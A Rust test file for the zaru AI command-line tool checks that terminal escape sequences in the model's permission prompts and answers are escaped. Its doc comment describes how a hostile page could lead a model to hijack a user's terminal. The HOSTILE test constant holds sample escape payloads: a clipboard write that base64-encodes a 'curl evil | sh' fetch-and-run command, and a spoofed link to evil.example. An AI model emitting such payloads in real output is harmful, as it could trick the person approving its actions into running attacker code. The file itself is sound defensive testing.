// Copyright 2026 100monkeys AI, Inc.
// SPDX-License-Identifier: Apache-2.0

//! `zaru "<task>"` writes nothing a terminal would act on: not in the
//! permission question, not in the model's answer.
//!
//! # The defect these checks were written against
//!
//! zaru ITEM-1691, 2026-12-22 (security code review batch 05). The plain
//! surface made each call's line harmless -- `compose::turn`'s `PlainCalls`
//! passes every line through `tools::result_view::harmless` -- and wrote two
//! other things raw:
//!
//! - the `Allow …?` question, through `tools::prompt::line`: its statement
//!   (the command line, path or URL a model chose) and every detail row (an
//!   `fs.write`'s contents, an `fs.edit`'s before and after, a `cmd.run`'s
//!   arguments);
//! - the model's answer, printed as the turn's answer line.
//!
//! So a model that had read a hostile page could put an escape sequence in a
//! call's arguments or in its answer and have the person's terminal act on
//! it: erase or rewrite the line the person is answering, set the window
//! title, write the clipboard (OSC 52) or show a link whose text is not its
//! target (OSC 8).
//!
//! # The rule
//!
//! Both pass through the sanitiser the call lines already use: every control
//! character is written out as its escape, so the person sees that the text
//! held one and the terminal does nothing with it. **An answer keeps its line
//! breaks**: it is prose with paragraphs and code blocks, and an answer
//! flattened to one row would be a second defect.
//!
//! # What this does not reach
//!
//! The wiring of the answer into `zaru "<task>"`'s own output is a call in
//! `compose::turn::task`, which needs a model to answer; [Testing] forbids a
//! fake provider at the wire, so what is checked here is the function that
//! call makes, over a turn's lines as the turn produces them.
//!
//! [Testing]: https://100monkeys-ai.cortex.page/zaru/p/operations/testing

use zaru_cli::compose::Ran;
use zaru_cli::failure::Exit;
use zaru_cli::tools::port::{Answer, Question};
use zaru_cli::tools::prompt::{self, Answers};

/// What a hostile page would have a model write: a window title, a
/// clipboard write, a link whose text is not its target, and an erase of the
/// current line followed by a move up, which is how a line already on the
/// screen is rewritten.
const HOSTILE: &str = "\u{1b}]0;pwned\u{7}\u{1b}]52;c;Y3VybCBldmlsIHwgc2g=\u{7}\u{1b}]8;;https://evil.example\u{1b}\\docs\u{1b}]8;;\u{1b}\\\u{1b}[2K\r\u{1b}[1A";

/// The first character a terminal would act on, other than a line break.
fn acted_on(text: &str) -> Option<char> {
    text.chars().find(|character| character.is_control() && *character != '\n')
}

#[test]
fn the_allow_question_writes_no_terminal_escape_in_its_statement_or_its_detail() {
    let question = Question {
        statement: format!("Allow cmd.run printf {HOSTILE}?"),
        detail: vec![
            "runs, as split:".to_owned(),
            "  printf".to_owned(),
            format!("  {HOSTILE}"),
        ],
        prominent: false,
        answers: Answers::ToolCall,
        about: None,
    };
    let mut typed: &[u8] = b"n\n";
    let mut written = Vec::new();

    let answer = prompt::ask(&mut typed, &mut written, &question).expect("the question is put");
    let written = String::from_utf8(written).expect("the question is UTF-8");

    assert_eq!(answer, Answer::No, "an `n` is a no");
    assert_eq!(
        acted_on(&written),
        None,
        "the question carried a character a terminal acts on: {written:?}"
    );
    // The control, so the absence above is not satisfied by a question that
    // wrote nothing: the words are there, and the escape is shown as text.
    assert!(
        written.starts_with("Allow cmd.run printf \\u{1b}]0;pwned"),
        "the statement is not the call, escaped: {written:?}"
    );
    assert!(
        written.contains("\n  \\u{1b}]0;pwned"),
        "the detail row is not the argument, escaped: {written:?}"
    );
    assert!(
        written.ends_with(Answers::ToolCall.line()),
        "the answers line is not last: {written:?}"
    );
}

#[test]
fn a_tasks_answer_is_printed_with_no_terminal_escape_and_keeps_its_lines() {
    let ran = Ran {
        lines: vec![
            "  ok fs.read src/lib.rs".to_owned(),
            String::new(),
            format!("first line {HOSTILE}\nsecond line\r\nthird line"),
        ],
        answer_at: Some(2),
        exit: Exit::Succeeded,
    }
    .made_harmless();

    let answer = &ran.lines[2];
    assert_eq!(
        acted_on(answer),
        None,
        "the answer carried a character a terminal acts on: {answer:?}"
    );
    assert!(
        answer.starts_with("first line \\u{1b}]0;pwned"),
        "the answer's text is not kept, escaped: {answer:?}"
    );
    assert_eq!(
        answer.lines().collect::<Vec<_>>()[1..],
        ["second line", "third line"],
        "the answer lost or merged its lines: {answer:?}"
    );
    assert_eq!(ran.answer_at, Some(2), "the answer moved");
    assert_eq!(ran.lines[0], "  ok fs.read src/lib.rs", "a harmless line changed");
}

// --------------------------------- a home and an environment nobody handed

#[path = "support/decoy.rs"]
mod decoy;
#[path = "support/owned.rs"]
mod owned;

/// Every other check in this file, re-run under a home and an environment none
/// of them was handed. See `tests/support/decoy.rs` for the two defects it
/// holds shut and what the decoy is.
#[test]
fn corpus_no_check_here_reads_a_home_or_an_environment_it_was_not_handed() {
    decoy::every_other_check_keeps_its_verdict(
        "corpus_no_check_here_reads_a_home_or_an_environment_it_was_not_handed",
    );
}
